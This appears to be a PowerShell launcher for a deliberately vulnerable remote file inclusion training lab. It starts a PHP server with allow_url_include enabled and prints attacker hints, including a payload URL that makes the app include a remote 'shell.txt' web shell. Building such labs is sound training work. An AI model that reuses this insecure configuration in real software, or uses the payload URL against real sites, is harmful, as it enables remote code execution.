#!/usr/bin/env pwsh
#requires -Version 5.1
<#
    Start the RFI lab on the PHP built-in server (no Docker required).

    Usage:  ./scripts/run.ps1
            $env:LAB_PORT = 9000; ./scripts/run.ps1
#>
$ErrorActionPreference = 'Stop'

$root = Split-Path -Parent $PSScriptRoot
$port = if ($env:LAB_PORT) { $env:LAB_PORT } else { '8081' }

Write-Host ""
Write-Host "  Aegis Lab 01 - Remote File Inclusion (Aurora Portal)" -ForegroundColor Yellow
Write-Host "  URL       : http://127.0.0.1:$port" -ForegroundColor Cyan
Write-Host "  Attacker  : python -m http.server 9099 --bind 127.0.0.1 --directory solution/payload" -ForegroundColor DarkGray
Write-Host "  Payload   : http://127.0.0.1:$port/?widget=http://127.0.0.1:9099/shell.txt" -ForegroundColor DarkGray
Write-Host "  Rotate    : php scripts/reset.php" -ForegroundColor DarkGray
Write-Host "  Stop      : Ctrl+C" -ForegroundColor DarkGray
Write-Host ""

Set-Location $root
php -d allow_url_include=1 -d allow_url_fopen=1 -d display_errors=0 -d log_errors=1 -d opcache.enable=0 -S "127.0.0.1:$port" -t public
